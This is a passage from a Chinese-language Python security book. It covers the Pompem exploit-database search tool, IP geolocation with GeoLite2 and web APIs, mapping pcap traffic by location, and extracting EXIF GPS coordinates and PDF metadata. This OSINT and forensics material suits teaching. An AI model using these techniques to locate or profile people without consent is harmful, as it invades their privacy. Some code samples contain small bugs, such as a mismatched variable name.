+ 2023-03-07 | Ubuntu Security Notice USN-5767-3 | https://packetstormsecurity.com/files/171255/Ubuntu-Security-Notice-USN-5767-3.html
```

我们也可以搜索特定协议中的漏洞：

```
$ python pompem.py -s ssh,ftp,mysql -txt
```

在源代码中，我们可以看到此工具用于搜索漏洞的各种服务。

例如，PacketStorm 类负责在服务 https://packetstormsecurity.com 中搜索漏洞。你可以在项目的 GitHub 仓库中找到以下代码：https://github.com/rfunix/Pompem/blob/master/core/scrapers.py：

```
class PacketStorm(Scraper):
    def __init__(self, key_word):
        Scraper.__init__(self)
        self.name_site = "Packet Storm Security"
        self.name_class = PacketStorm.__name__
        self.base_url = "https://packetstormsecurity.com"
        self.key_word = key_word
        self.url = "https://packetstormsecurity.com/search/files/page{0}/?q={1}"
        self.page_max = 2
        self.list_result = []
        self.regex_item = re.compile(r'(?ms)(<dl id="[^"]*?".*?<\/dl>)')
        self.regex_url = re.compile(r'href="(/files/\d+?/[^"]*?)"')
        self.regex_date = re.compile(r'href="/files/date/(\d{4}-\d{2}-\d{2})')
        self.regex_name = re.compile(r'href="/files/\d+?/[^"]*?".*?title.*?>([^<]*?)<')
    def run(self, ):
        for page in range(self.page_max):
            try:
                url_search = self.url.format(page + 1, self.key_word)
                req_worker = RequestWorker(url_search)
                req_worker.start()
                self.list_req_workers.append(req_worker)
            except Exception as e:
                import traceback
                traceback.print_exc()
        self._get_results()
    def _parser(self, html):
        for item in self.regex_item.finditer(html):
            item_html = item.group(0)
            dict_result = {}
            url_exploit = "{0}{1}".format(
                self.base_url,
                self.regex_url.search(item_html).group(1))
            dict_result['url'] = url_exploit
            dict_result['date'] = self.regex_date.search(item_html).group(1)
            dict_result['name'] = self.regex_name.search(item_html).group(1)
            self.list_result.append(dict_result)
```

例如，如果我们正在搜索与 Python 相关的漏洞，以下是该工具用于执行搜索的主要服务：

- https://nvd.nist.gov/vuln/search/results?form_type=Basic&results_type=overview&query=python&search_type=all&isCpeNameSearch=false
- https://0day.today/search?search_request=python
- https://cxsecurity.com/search/wlb/DESC/AND/2023.2.26.1999.1.1/0/10/python/
- https://packetstormsecurity.com/search/?q=python&s=files

正如我们所看到的，Pompem 是我们能找到的最完整的工具之一，可用于搜索任何操作系统、服务器或服务，或任何制造商的任何设备的漏洞和利用代码。由于它在最重要的数据库中执行查询，其信息始终更新了最新的安全漏洞。

## 总结

在本章中，目标是提供特定的搜索引擎以获取有关漏洞的更多信息。我们分析了用于搜索 CVE 标识符的主要数据库，以及我们如何使用 Python 自动化提取过程。

在下一章中，我们将介绍 Python 中用于提取 IP 地址地理定位信息、从图像和 PDF 文档中提取元数据以及识别网站所用 Web 技术的主要模块。此外，我们还将介绍如何为 Chrome 和 Firefox 浏览器提取元数据，以及与存储在 SQLite 数据库中的下载、Cookie 和历史记录数据相关的信息。

## 问题

在结束之际，这里有一系列问题供你测试对本章材料的掌握程度。你可以在 *附录* 的 *评估* 部分找到答案：

1. 什么是漏洞利用，你如何攻击一个漏洞？
2. 从漏洞的角度来看，CVSS 代码的含义是什么？
3. 哪个组织负责创建和维护 CVE 数据库？
4. 哪个服务可用于查找有关常见漏洞的数据，并按供应商、产品、注册日期和漏洞类型对其类别进行组织？
5. 你可以使用 Vulners API 的哪个方法来获取特定 CVE 标识符的参考信息？

## 延伸阅读

- **Vulners API**：https://github.com/vulnersCom/api
- **Vulners 示例**：https://github.com/vulnersCom/api/tree/master/samples

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_450_0.png)

# 第 5 部分

## Python 取证

在本节中，你将学习应用取证技术的工具，使用 Python 从文档、图像和浏览器中提取元数据，执行暴力破解攻击，并应用加密技术和代码混淆。

本书的这一部分包含以下章节：

- 第 12 章，从文档、图像和浏览器中提取地理定位和元数据
- 第 13 章，用于暴力破解攻击的 Python 工具
- 第 14 章，加密和代码混淆

## 12

### 从文档、图像和浏览器中提取地理位置和元数据

元数据由一系列标签组成，用于描述文件的各种信息。它们存储的信息可能因文件的创建方式、格式、作者、创建日期和操作系统而有很大差异。

本章涵盖了我们在 Python 中用于提取地理位置 IP 地址信息、从图像和文档中提取元数据以及识别网站所用 Web 技术的主要模块。此外，我们还将介绍如何从 Chrome 和 Firefox 浏览器中提取元数据，以及提取存储在 **SQLite** 数据库中的下载、Cookie 和历史记录数据相关信息。

本章将为我们提供关于不同工具的基础知识，这些工具将用于了解特定 IP 地址的地理位置，并从文档、图像和浏览器等多种资源中提取元数据。

本章将涵盖以下主题：

- 使用 python-geoip 和 maxminddb-geolite2 提取地理位置信息
- 使用 exif 工具和 PIL Python 模块从图像中提取元数据
- 使用 PyPDF2 和 PyMuPDF 模块从 PDF 文档中提取元数据
- 识别网站所用的技术
- 从 Web 浏览器中提取元数据

## 技术要求

在开始阅读本章之前，你应该了解 Python 编程的基础知识，并具备一些 HTTP 基础知识。我们将使用 Python 3.10 版本，可从 www.python.org/downloads 获取。

本章的示例和源代码可在 GitHub 仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 中找到。

查看以下视频以了解实际代码：https://packt.link/Chapter12。

## 提取地理位置信息

从 IP 地址或域名获取地理位置的一种方法是使用提供位置数据（如国家、纬度和经度）的服务。在以简单方式提供此信息的服务中，hackertarget.com 是一个提供高质量位置数据的流行服务 (https://hackertarget.com/geoip-ip-location-lookup)。该服务还提供了一个 REST API，用于通过 https://api.hackertarget.com/geoip/?q=8.8.8.8 端点从 IP 地址获取地理位置：

```
IP Address: 8.8.8.8
Country: United States
State: California
City: Los Angeles
Latitude: 34.0544
Longitude: -118.2441
```

我们可以使用类似的服务来获取地理位置，例如 https://ip-api.com。该服务提供了一个端点，用于通过 IP 地址获取地理位置：http://ip-api.com/json/8.8.8.8。在下面的脚本中，我们使用此服务和 requests 模块来获取包含地理位置信息的 JSON 响应。你可以在 geolocation 文件夹中的 ip_geolocation.py 文件中找到以下代码：

```
import requests

class IPGeolocation(object):
    def __init__(self, ip_address):
        self.latitude = ''
        self.longitude = ''
        self.country = ''
        self.city = ''
        self.time_zone = ''
        self.ip_address = ip_address
        self.get_location()
    def get_location(self):
        json_request = requests.get('http://ip-api.com/json/%s' % self.ip_address).json()
        print(json_request)
        if 'country' in json_request.keys():
            self.country = json_request['country']
        if 'countryCode' in json_request.keys():
            self.country_code = json_request['countryCode']
        if 'timezone' in json_request.keys():
            self.time_zone = json_request['timezone']
        if 'city' in json_request.keys():
            self.city = json_request['city']
        if 'lat' in json_request.keys():
            self.latitude = json_request['lat']
        if 'lon' in json_request.keys():
            self.longitude = json_request['lon']
if __name__ == '__main__':
    geolocation = IPGeolocation('151.101.1.168')
    print(geolocation.__dict__)
```

上述脚本的输出将如下所示：

```
{'status': 'success', 'country': 'United States', 'countryCode': 'US',
'region': 'CA', 'regionName': 'California', 'city': 'San Francisco',
'zip': '94107', 'lat': 37.721, 'lon': -122.391, 'timezone': 'America/
Los_Angeles', 'isp': 'Fastly, Inc.', 'org': 'Fastly, Inc.', 'as': 'AS54113
Fastly, Inc.', 'query': '151.101.1.168'}
{'latitude': 37.721, 'longitude': -122.391, 'country': 'United States',
'city': 'San Francisco', 'time_zone': 'America/Los_Angeles', 'ip_address':
'151.101.1.168', 'country_code': 'US'}
```

## 用于提取地理位置信息的 Python 模块

既然我们已经回顾了一些从 IP 地址获取地理位置的服务，接下来我们将回顾 Python 中用于获取此信息的主要模块。我们将使用以下模块：

- **geoip-python3**：为 Python 提供 GeoIP 功能 (https://pypi.org/project/python-geoip-python3)
- **python-geoip-geolite2**：提供对 geolite2 数据库的访问。此产品包含由 MaxMind 创建的 GeoLite2 数据，可从 http://www.maxmind.com 获取
- **geoip2**：提供对 GeoIP2 Web 服务和数据库的访问 (https://github.com/maxmind/GeoIP2-python, https://pypi.org/project/geoip2/)
- **maxminddb-geolite2**：提供一个简单的 MaxMindDB 读取器扩展 (https://github.com/rr2do2/maxminddb-geolite2)

geoip-python3 和 python-geoip-geolite2 可以使用以下命令安装：

```
$ pip install python-geoip-python3
$ pip install python-geoip-geolite2
```

在下面的脚本中，我们将使用 lookup() 方法从 IP 地址获取地理位置。你可以在 geolocation 文件夹中的 geoip_python3.py 文件中找到以下代码：

```
import argparse
import socket
from geoip import geolite2
import json
parser = argparse.ArgumentParser(description='Get IP Geolocation info')
parser.add_argument('--hostname', action="store", dest="hostname",
    required=True)
given_args = parser.parse_args()
hostname = given_args.hostname
ip_address = socket.gethostbyname(hostname)
print("IP address: {0}".format(ip_address))
geolocation = geolite2.lookup(ip_address)
if geolocation is not None:
    print('Country: ',geolocation.country)
    print('Time zone: ', geolocation.timezone)
    print('Location: ', geolocation.location)
```

在下面的输出中，我们可以看到使用 python.org 域名作为主机名执行上述脚本的结果：

```
$ python geoip_python3.py --hostname python.org
IP address: 151.101.129.168
Country:  US
Time zone:  America/New_York
Location:  (42.9956, -71.4548)
```

现在我们将回顾 geoip2 模块。我们可以使用以下命令安装它：

```
$ pip install geoip2
```

在下面的脚本中，我们使用此模块通过 GeoLite2-City.mmdb 数据库从 IP 地址获取地理位置。你可以在 geolocation 文件夹中的 geoip2_python3.py 文件中找到以下代码：

```
import argparse
import geoip2.database
import socket

def geolocation(ip_address):
    with geoip2.database.Reader('GeoLite2-City.mmdb') as gi:
        rec = gi.city(ip_address)
        city = rec.city.name
        region = rec.subdivisions.most_specific.name
        country = rec.country.name
        continent = rec.continent.name
        latitue = rec.location.latitude
        longitude = rec.location.longitude
        print(f'[*] Target: {ip_address} Geo-located.')
        print(f'[+] {city}, {region}, {country}, {continent}')
        print(f'[+] Latitude: {latitue}, Longitude: {longitude}')

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='Get IP Geolocation info')
    parser.add_argument('--hostname', action="store",
        dest="hostname",default='python.org')
    given_args = parser.parse_args()
    hostname = given_args.hostname
    ip_address = socket.gethostbyname(hostname)
    geolocation(ip_address)
```

在下面的输出中，我们可以看到使用 python.org 域名作为主机名执行上述脚本的结果：

```
$ python geoip2_python3.py --hostname scanme.nmap.org
[*] Target: 45.33.32.156 Geo-located.
[+] Fremont, California, United States, North America
[+] Latitude: 37.5625, Longitude: -122.0004
```

在下面的示例中，目标是读取一个 pcap 文件并获取通信中涉及的数据包的地理位置。为此任务，我们引入了一个名为 dpkt (https://pypi.org/project/dpkt) 的新模块，它允许你读取 pcap 文件中的数据包。你可以在 geolocation 文件夹中的 geolocation_packets_pcap.py 文件中找到以下代码：

```
import dpkt
import socket
import geoip2.database
import argparse
def geolocation(ip_address):
    try:
        with geoip2.database.Reader('GeoLite2-City.mmdb') as gi:
            rec = gi.city(ip_address)
            city = rec.city.name
            country = rec.country.name
            continent = rec.continent.name
            latitue = rec.location.latitude
            longitude = rec.location.longitude
            return f'{city}, {country}, {continent}, {latitue} {longitude}'
    except Exception as e:
        print(f'{"":>3}[-] Exception: {e.__class__.__name__}')
```

在前面的代码中，我们定义了一个函数，该函数接受IP地址作为参数，并使用数据库GeoLite2-City.mmdb获取其地理位置。我们继续编写一个函数，该函数允许我们读取pcap文件中找到的每个数据包，并获取源IP地址和目标IP地址：

```python
def read_pcap(pcap_file):
    for ts, buf in pcap_file:
        try:
            eth = dpkt.ethernet.Ethernet(buf)
            ip = eth.data
            src = socket.inet_ntoa(ip.src)
            dst = socket.inet_ntoa(ip.dst)
            print(f'[+] Src: {geolocation(src)} --> Dst: {geolocation(dst)}')
        except Exception as exception:
            print(f'{"":>3}[-] Exception: {exception}')
            pass
```

最后，我们的主程序允许向用户询问输入文件，并使用dpkt模块读取作为参数传递的pcap文件。

```python
if __name__ == '__main__':
    parser = argparse.ArgumentParser(usage='python3 geo_print PCAP_FILE')
    parser.add_argument('--pcap', type=str, help="specify the name of the PCAP file")
    args = parser.parse_args()
    pcap = args.pcap
    with open(pcap, 'rb') as file:
        pcap = dpkt.pcap.Reader(file)
        read_pcap(pcap)
```

在下面的输出中，我们可以看到使用geolocation.pcap文件执行前面脚本的结果，该文件包含参与通信的数据包。

```
$ python geolocation_packets_pcap.py --pcap geolocation.pcap
[+] Src: Naju, South Korea, Asia, 34.9066 126.6651 --> Dst: Brighton, United Kingdom, Europe, 50.8309 -0.1635
[+] Src: None, United States, North America, 37.751 -97.822 --> Dst: None, United States, North America, 37.751 -97.822
[+] Src: None, United States, North America, 37.751 -97.822 --> Dst: None, United States, North America, 37.751 -97.822
[+] Src: None, South Korea, Asia, 37.5112 126.9741 --> Dst: None, Saudi Arabia, Asia, 25.0 45.0
[+] Src: None, United States, North America, 37.751 -97.822 --> Dst: Aomori, Japan, Asia, 40.8167 140.7333
[+] Src: None, Singapore, Asia, 1.3667 103.8 --> Dst: None, United States, North America, 37.751 -97.822
[+] Src: None, Japan, Asia, 35.69 139.69 --> Dst: None, Japan, Asia, 35.69 139.69
[+] Src: Gourock, United Kingdom, Europe, 55.9616 -4.8179 --> Dst: None, United States, North America, 37.751 -97.822
[+] Src: None, Australia, Oceania, -33.494 143.2104 --> Dst: Prague, Czechia, Europe, 50.05 14.4
```

现在，我们将回顾maxminddb-geolite2模块。我们可以使用以下命令安装它：

```
$ pip install maxminddb-geolite2
```

在下面的脚本中，我们可以看到一个如何使用maxminddb-geolite2模块的示例。你可以在geolocation文件夹内的maxminddb_geolite2_reader.py文件中找到以下代码：

```python
import socket
from geolite2 import geolite2
import argparse
import json
parser = argparse.ArgumentParser(description='Get IP Geolocation info')
parser.add_argument('--hostname', action="store", dest="hostname",
                    default='python.org')
given_args = parser.parse_args()
hostname = given_args.hostname
ip_address = socket.gethostbyname(hostname)
print("IP address: {0}".format(ip_address))
reader = geolite2.reader()
response = reader.get(ip_address)
print (json.dumps(response,indent=4))
print ("Continent:",json.dumps(response['continent']['names']
['en'],indent=4))
print ("Country:",json.dumps(response['country']['names']['en'],indent=4))
print ("Latitude:",json.dumps(response['location']['latitude'],indent=4))
print ("Longitude:",json.dumps(response['location']['longitude'],indent=4))
print ("Time zone:",json.dumps(response['location']['time_zone'],indent=4))
```

在下面的输出中，我们可以看到使用python.org域名作为主机名执行前面脚本的结果：

```
$ python maxminddb_geolite2_reader.py --hostname python.org
IP address: 151.101.193.168
{
    "city": {
        "geoname_id": 5391959,
        "names": {
            "de": "San Francisco",
            "en": "San Francisco",
            "es": "San Francisco",
            "fr": "San Francisco",
            "ja": "\u30b5\u30f3\u30d5\u30e9\u30f3\u30b7\u30b9\u30b3",
            "pt-BR": "S\u00e3o Francisco",
            "ru": "\u0421\u0430\u043d-\u0424\u0440\u0430\u043d\u0446\u0438\u0441\u043a\u043e",
            "zh-CN": "\u65e7\u91d1\u5c71"
        }
    },
    "continent": {
        "code": "NA",
        "geoname_id": 6255149,
        "names": {
            "de": "Nordamerika",
            "en": "North America",
            "es": "Norteam\u00e9rica",
            "fr": "Am\u00e9rique du Nord",
            "ja": "\u5317\u30a2\u30e1\u30ea\u30ab",
            "pt-BR": "Am\u00e9rica do Norte",
            "ru": "\u0421\u0435\u0432\u0435\u0440\u043d\u0430\u044f \u0410\u043c\u0435\u0440\u0438\u043a\u0430",
            "zh-CN": "\u5317\u7f8e"
        }
    },
    "country": {
        "geoname_id": 6252001,
        "iso_code": "US",
        "names": {
            "de": "Vereinigte Staaten",
            "en": "United States",
            "es": "Estados Unidos",
            "fr": "\u00c9tats-Unis",
            "ja": "\u7c73\u56fd",
            "pt-BR": "Estados Unidos",
            "ru": "\u0421\u0448\u0430",
            "zh-CN": "\u7f8e\u56fd"
        }
    },
    "location": {
        "accuracy_radius": 1000,
        "latitude": 37.7749,
        "longitude": -122.4194,
        "metro_code": 807,
        "time_zone": "America/Los_Angeles"
    },
    "maxmind": {
        "queries_remaining": 4999
    },
    "registered_country": {
        "geoname_id": 6252001,
        "iso_code": "US",
        "names": {
            "de": "Vereinigte Staaten",
            "en": "United States",
            "es": "Estados Unidos",
            "fr": "\u00c9tats-Unis",
            "ja": "\u7c73\u56fd",
            "pt-BR": "Estados Unidos",
            "ru": "\u0421\u0448\u0430",
            "zh-CN": "\u7f8e\u56fd"
        }
    },
    "subdivisions": [
        {
            "geoname_id": 5332921,
            "iso_code": "CA",
            "names": {
                "de": "Kalifornien",
                "en": "California",
                "es": "California",
                "fr": "Californie",
                "ja": "\u30ab\u30ea\u30d5\u30a9\u30eb\u30cb\u30a2",
                "pt-BR": "Calif\u00f3rnia",
                "ru": "\u041a\u0430\u043b\u0438\u0444\u043e\u0440\u043d\u0438\u044f",
                "zh-CN": "\u52a0\u5dde"
            }
        }
    ]
}
```

在前面的输出中，我们可以看到关于城市、大洲和国家的信息。我们继续查看输出，其中可以突出显示有关纬度、经度、时区、邮政编码、注册国家以及国家内行政区划的信息：

```json
"location": {
    "accuracy_radius": 1000,
    "latitude": 37.7697,
    "longitude": -122.3933,
    "metro_code": 807,
    "time_zone": "America/Los_Angeles"
},
"postal": {
    "code": "94107"
},
"registered_country": {
    "geoname_id": 6252001,
    "iso_code": "US",
    "names": {
        "de": "USA",
        "en": "United States",
        "es": "Estados Unidos",
        "fr": "\u00c9tats-Unis",
        "ja": "\u30a2\u30e1\u30ea\u30ab\u5408\u8846\u56fd",
        "pt-BR": "Estados Unidos",
        "ru": "\u0421\u0428\u0410",
        "zh-CN": "\u7f8e\u56fd"
    }
},
"subdivisions": [
    {
        "geoname_id": 5332921,
        "iso_code": "CA",
        "names": {
            "de": "Kalifornien",
            "en": "California",
            "es": "California",
            "fr": "Californie",
            "ja": "\u30ab\u30ea\u30d5\u30a9\u30eb\u30cb\u30a2\u5dde",
            "pt-BR": "Calif\u00f3rnia",
            "ru": "\u041a\u0430\u043b\u0438\u0444\u043e\u0440\u043d\u0438\u044f",
            "zh-CN": "\u52a0\u5229\u798f\u5c3c\u4e9a\u5dde"
        }
    }
]
}
Continent: "North America"
Country: "United States"
Latitude: 37.7697
Longitude: -122.3933
Time zone: "America/Los_Angeles"
```

我们以地理位置的摘要结束输出，显示有关大洲、国家、纬度、经度和时区的信息。

既然我们已经回顾了从IP地址或域名获取地理位置的主要模块，接下来我们将回顾Python中用于从图像中提取元数据的主要模块。

## 从图像中提取元数据

在本节中，我们将探讨如何使用PIL模块从图像中提取EXIF元数据。**可交换图像文件格式（EXIF）**是一种为特定图像格式添加元数据的规范。通常，JPEG和TIFF图像包含此类元数据。EXIF标签通常包含用于拍摄图像的相机详细信息和设置，但也可能包含更有趣的信息，如作者版权和地理位置数据。

## EXIF与PIL模块简介

我们在Python中用于处理和操作图像的主要模块之一是**Python Imaging Library (PIL)**。PIL模块允许我们提取EXIF格式的图像元数据。我们可以通过以下命令安装它：

```
$ pip install pillow
```

EXIF是一种规范，它规定了保存图像时必须遵循的规则，并定义了如何在图像和音频文件中存储元数据。该规范目前应用于大多数移动设备和数码相机。PIL.ExifTags模块允许我们以以下格式从TAGS和GPSTAGS中提取信息：

```
>>> import PIL.ExifTags
>>> help(PIL.ExifTags)
Help on module PIL.ExifTags in PIL:
NAME
    PIL.ExifTags
DATA
    GPSTAGS = {0: 'GPSVersionID', 1: 'GPSLatitudeRef', 2: 'GPSLatitude',
    3...
    TAGS = {11: 'ProcessingSoftware', 254: 'NewSubfileType', 255:
    'Subfile...
```

ExifTags包含一个字典结构，其中包含许多知名EXIF标签的常量和名称。在下面的输出中，我们可以看到TAGS.values()方法返回的所有标签：

```
>>> from PIL.ExifTags import TAGS
>>> print(TAGS.values())
dict_values(['ProcessingSoftware', 'NewSubfileType', 'SubfileType',
'ImageWidth', 'ImageLength', 'BitsPerSample', 'Compression',
'PhotometricInterpretation', 'Thresholding', 'CellWidth', 'CellLength',
'FillOrder', 'DocumentName', 'ImageDescription', 'Make', 'Model',
'StripOffsets', 'Orientation', 'SamplesPerPixel', 'RowsPerStrip',
'StripByteCounts', 'MinSampleValue', 'MaxSampleValue', 'XResolution',
'YResolution', 'PlanarConfiguration', 'PageName', 'FreeOffsets',
'FreeByteCounts',
...
```

在前面的输出中，我们可以看到一些可以处理的标签值，以便从图像中获取元数据信息。既然我们已经回顾了可以从图像中提取的主要标签，接下来我们将继续分析PIL模块中用于从这些标签中提取信息的子模块。

## 从图像中获取EXIF数据

在本节中，我们将探讨用于从图像中获取EXIF元数据的PIL子模块。

首先，我们导入PIL.image和PIL.TAGS模块。PIL是Python中的一个图像处理模块，支持多种文件格式，并具有强大的图像处理能力。然后，我们遍历结果并打印值。在此示例中，要获取EXIF数据，我们可以使用_getexif()方法。你可以在exiftags文件夹中的get_exif_tags.py文件中找到以下代码：

```
from PIL import Image
from PIL.ExifTags import TAGS
def get_exif_tags():
    ret = {}
    i = Image.open('images/image.jpg')
    info = i._getexif()
    for tag, value in info.items():
        decoded = TAGS.get(tag, tag)
        ret[decoded] = value
    return ret
print(get_exif_tags())
```

在前面的脚本中，我们使用_getexif()方法从images文件夹中的图像获取EXIF标签信息。在下面的输出中，我们可以看到前面脚本的执行结果：

```
$ python get_exif_tags.py
{'GPSInfo': {0: b'\x00\x00\x02\x02', 1: 'N', 2: (32.0, 4.0, 43.49), 3:
'E', 4: (131.0, 28.0, 3.28), 5: b'\x00', 6: 0.0}, 'ResolutionUnit': 2,
'ExifOffset': 146, 'Make': 'Canon', 'Model': 'Canon EOS-5', 'Software':
'Adobe Photoshop CS2 Windows', 'DateTime': '2008:03:09 22:00:01',
'YResolution': 300.0, 'Copyright': 'Frank Noort', 'XResolution': 300.0,
'Artist': 'Frank Noort', 'ExifVersion': b'0220', 'ImageUniqueID':
'2BF3A9E97BC886678DE12E6EB8835720', 'DateTimeOriginal': '2002:10:28
11:05:09'}
```

我们可以使用返回给定图像路径的EXIF标签元数据的函数来迭代前面的脚本。你可以在exiftags文件夹中的extractDataFromImages.py文件中找到以下代码：

```
def get_exif_metadata(image_path):
    exifData = {}
    image = Image.open(image_path)
    if hasattr(image, '_getexif'):
        exifinfo = image._getexif()
        if exifinfo is not None:
            for tag, value in exifinfo.items():
                decoded = TAGS.get(tag, tag)
                exifData[decoded] = value
    decode_gps_info(exifData)
    return exifData
```

我们可以通过将信息解码为经纬度值格式来改进与GPSInfo相关的信息。convert_to_degress(values)方法允许我们将EXIF中存储的GPS坐标转换为浮点格式的度数。在decode_gps_info(exif)方法中，我们提供一个EXIF对象作为参数，该对象包含存储在GPSInfo对象中的信息，解码该信息并解析与地理参考相关的数据：

```
def convert_to_degress(value):
    d = float(value[0])
    m = float(value[1])
    s = float(value[2])
    return d + (m / 60.0) + (s / 3600.0)
def decode_gps_info(exif):
    gpsinfo = {}
    if 'GPSInfo' in exif:
        for key in exif['GPSInfo'].keys():
            decode = GPSTAGS.get(key,key)
            gpsinfo[decode] = exif['GPSInfo'][key]
        exif['GPSInfo'] = gpsinfo
        latitude = exif['GPSInfo']['GPSLatitude']
        latitude_ref = exif['GPSInfo']['GPSLatitudeRef']
        longitude = exif['GPSInfo']['GPSLongitude']
        longitude_ref = exif['GPSInfo']['GPSLongitudeRef']
        if latitude:
            latitude_value = convert_to_degress(latitude)
            if latitude_ref != 'N':
                latitude_value = -latitude_value
        else:
            return {}
        if longitude:
            longitude_value = convert_to_degress(longitude)
            if longitude_ref != 'E':
                longitude_value = -longitude_value
        exif['GPSInfo'] = {"Latitude" : latitude_value, "Longitude" : longitude_value}
```

在前面的脚本中，我们解析EXIF数组中包含的信息。如果该数组包含与GPSInfo对象中的地理定位相关的信息，那么我们继续提取该对象中包含的GPS元数据信息。以下代表我们的主函数printMetadata()，它从images目录中的图像提取元数据：

```
def printMetadata():
    for dirpath, dirnames, files in os.walk("images"):
        for name in files:
            print("[+] Metadata for file: %s " %(dirpath+os.path.sep+name))
            try:
                exifData = {}
                exif = get_exif_metadata(dirpath+os.path.sep+name)
                for metadata in exif:
                    print("Metadata: %s - Value: %s " %(metadata, exif[metadata]))
                print("\n")
            except:
                import sys, traceback
                traceback.print_exc(file=sys.stdout)
if __name__ == "__main__":
    printMetadata()
```

在下面的输出中，我们获取与GPSInfo对象相关的经纬度信息：

```
$ python extractDataFromImages.py
[+] Metadata for file: images/image.jpg
{'GPSVersionID': b'\x00\x02\x02', 'GPSLatitudeRef': 'N',
'GPSLatitude': (32.0, 4.0, 43.49), 'GPSLongitudeRef': 'E', 'GPSLongitude':
(131.0, 28.0, 3.28), 'GPSAltitudeRef': b'\x00', 'GPSAltitude': 0.0}
Metadata: GPSInfo - Value: {'Latitude': 32.078747222222226, 'Longitude':
131.46757777777778}
Metadata: ResolutionUnit - Value: 2
Metadata: ExifOffset - Value: 146
Metadata: Make - Value: Canon
Metadata: Model - Value: Canon EOS-5
...
```

还有其他支持EXIF数据提取的模块，例如ExifRead模块（https://pypi.org/project/ExifRead）。我们可以通过以下命令安装此模块：

```
$ pip install exifread
```

在此示例中，我们使用此模块来获取EXIF数据。你可以在exiftags文件夹中的tags_exifRead.py文件中找到以下代码：

```
import exifread
file = open('images/image.jpg', 'rb')
tags = exifread.process_file(file)
for tag in tags.keys():
    print("Key: %s, value %s" % (tag, tags[tag]))
```

在前面的脚本中，我们以读取/二进制模式打开图像文件，并使用exifread模块的process_file()方法，我们可以以字典格式获取所有标签，将EXIF标签的名称映射到它们的值。最后，我们使用keys()方法遍历此字典以获取所有EXIF标签。在下面的部分输出中，我们可以看到前面脚本的执行结果：

```
$ python tags_exifRead.py
Key: Image Make, value Canon
```

## 从PDF文档中提取元数据

文档元数据是存储在文件内部的一种信息，用于提供关于该文件的附加信息。这些信息可能与创建文档所用的软件、作者或组织的名称，以及文件创建或修改的日期和时间有关。

每个应用程序存储元数据的方式不同，文档中存储的元数据量几乎总是取决于创建文档所用的软件。在本节中，我们将介绍如何使用 PyPDF2 和 PyMuPDF 模块从 PDF 文档中提取元数据。

## 使用 PyPDF2 提取元数据

我们将从 PyPDF2 开始，其模块可以通过以下命令直接安装：

```
$ pip install PyPDF2
```

该模块为我们提供了使用 `PdfFileReader` 类和 `getDocumentInfo()` 方法提取文档信息的能力，该方法返回一个包含文档数据的字典。

我们可以先使用 `PdfFileReader` 类的 `getNumPages()` 方法提取页数。我们也可以使用 `pdfinfo` 命令的输出来获取此信息。你可以在 pypdf2 文件夹中的 `get_num_pages_pdf.py` 文件中找到以下代码：

```
from PyPDF2 import PdfFileReader
pdf = PdfFileReader(open('pdf/XMPSpecificationPart3.pdf','rb'))
print(str(pdf.getNumPages()))
from subprocess import check_output
def get_num_pages(pdf_path):
    output = check_output(["pdfinfo", pdf_path]).decode()
    pages_line = [line for line in output.splitlines() if "Pages:" in line][0]
    num_pages = int(pages_line.split(":")[1])
    return num_pages
print(get_num_pages('pdf/XMPSpecificationPart3.pdf'))
```

以下脚本允许我们获取 pdf 文件夹中所有可用 PDF 文档的元数据。你可以在 pypdf2 文件夹中的 `extractDataFromPDF.py` 文件中找到以下代码：

```
from PyPDF2 import PdfReader, PdfFileWriter
import os, time, os.path, stat
from PyPDF2.generic import NameObject, createStringObject
def get_metadata():
    for dirpath, dirnames, files in os.walk("pdf"):
        for data in files:
            ext = data.lower().rsplit('.', 1)[-1]
            if ext in ['pdf']:
                print("[--- Metadata : " + "%s ", (dirpath+os.path.sep+data))
                print("--------------------------------------------------")
                pdfReader = PdfReader(open(dirpath+os.path.sep+data, 'rb'))
                info = pdfReader.getDocumentInfo()
                for metaItem in info:
                    print ('[+] ' + metaItem.strip( '/' ) + ': ' + info[metaItem])
                pages = pdfReader.getNumPages()
                print ('[+] Pages:', pages)
                layout = pdfReader.getPageLayout()
                print ('[+] Layout: ' + str(layout))
```

在前面的代码中，我们使用 `os` 模块中的 `walk` 函数来遍历特定目录中包含的所有文件和目录。一旦我们验证了目标存在，我们就使用 `os.walk(target)` 函数，该函数允许我们对目标进行深入遍历，并且对于找到的每个文件，它将分析其扩展名，并在扩展名受支持时调用相应的函数来打印元数据。对于在 pdf 文件夹中找到的每个 PDF 文档，我们都在调用 `getDocumentInfo()`、`getNumPages()` 和 `getPageLayout()` 方法。

**可扩展元数据平台 (XMP)** 是另一种元数据规范，通常应用于 PDF 类型的文件，但也适用于 JPEG、GIF、PNG 等。此规范包含更通用的数据，例如有关标题、创建者和描述的信息。

该模块为我们提供了使用 `PdfFileReader` 类和 `getXmpMetadata()` 方法提取 XMP 数据的能力，该方法返回一个 `XmpInformation` 类型的类。在下面的代码中，我们使用此方法获取与文档相关的 XMP 信息，例如贡献者、发布者和 PDF 版本：

```
xmpinfo = pdfReader.getXmpMetadata()
if hasattr(xmpinfo, 'dc_contributor'): print ('[+] Contributor:', xmpinfo.dc_contributor)
if hasattr(xmpinfo, 'dc_identifier'): print ('[+] Identifier:', xmpinfo.dc_identifier)
if hasattr(xmpinfo, 'dc_date'): print ('[+] Date:', xmpinfo.dc_date)
if hasattr(xmpinfo, 'dc_source'): print ('[+] Source:', xmpinfo.dc_source)
if hasattr(xmpinfo, 'dc_subject'): print ('[+] Subject:', xmpinfo.dc_subject)
if hasattr(xmpinfo, 'xmp_modifyDate'): print ('[+] ModifyDate:', xmpinfo.xmp_modifyDate)
if hasattr(xmpinfo, 'xmp_metadataDate'): print ('[+] MetadataDate:', xmpinfo.xmp_metadataDate)
if hasattr(xmpinfo, 'xmpmm_documentId'): print ('[+] DocumentId:', xmpinfo.xmpmm_documentId)
if hasattr(xmpinfo, 'xmpmm_instanceId'): print ('[+] InstanceId:', xmpinfo.xmpmm_instanceId)
if hasattr(xmpinfo, 'pdf_keywords'): print ('[+] PDF-Keywords:', xmpinfo.pdf_keywords)
if hasattr(xmpinfo, 'pdf_pdfversion'): print ('[+] PDF-Version:', xmpinfo.pdf_pdfversion)
if hasattr(xmpinfo, 'dc_publisher'):
    for published in xmpinfo.dc_publisher:
        if publisher:
            print ("[+] Publisher:\t" + publisher)
```

